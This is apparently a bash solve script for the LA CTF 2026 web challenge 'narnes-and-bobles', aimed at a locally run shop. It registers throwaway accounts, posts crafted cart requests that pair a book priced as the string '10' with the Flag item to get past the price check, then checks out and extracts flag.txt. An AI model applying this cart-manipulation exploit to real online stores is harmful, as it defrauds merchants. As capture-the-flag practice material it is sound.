#!/usr/bin/env bash
# narnes-and-bobles, LA CTF 2026. Usage: ./narnes-and-bobles.sh http://127.0.0.1:3000 books.json
# Start the shop from the archive first. books.json is part of its source code.
set -euo pipefail
base=${1:?address of the shop}; books=${2:?path to books.json}
work=$(mktemp -d); trap 'rm -rf "$work"' EXIT
call() { curl -sS -b "$work/jar" -c "$work/jar" "$@"; }

read -r text plain flag < <(node -e '
  const books = JSON.parse(require("fs").readFileSync(process.argv[1], "utf8"));
  const id = (test) => books.find(test).id;
  console.log(id((b) => typeof b.price === "string"), id((b) => b.price === 20), id((b) => b.title === "Flag"));
' "$books")

visitor() { rm -f "$work/jar"; call -o /dev/null --data "username=u$RANDOM$RANDOM&password=x" "$base/register"; }
add() {
  local list; list=$(printf ',{"book_id":"%s","is_sample":0}' "$@")
  call -H 'content-type: application/json' --data "{\"products\":[${list:1}]}" "$base/cart/add"; echo
}

visitor; echo -n "empty cart, the flag:                      "; add "$flag"
visitor; echo -n "empty cart, a normal book and the flag:    "; add "$plain" "$flag"
visitor; echo -n "one book in the cart, then \"10\" and flag:  "; add "$plain" >/dev/null; add "$text" "$flag"
visitor; echo -n "empty cart, the \"10\" book and the flag:    "; add "$text" "$flag"
call -X POST "$base/cart/checkout" -o "$work/order.zip"
unzip -p "$work/order.zip" flag.txt; echo
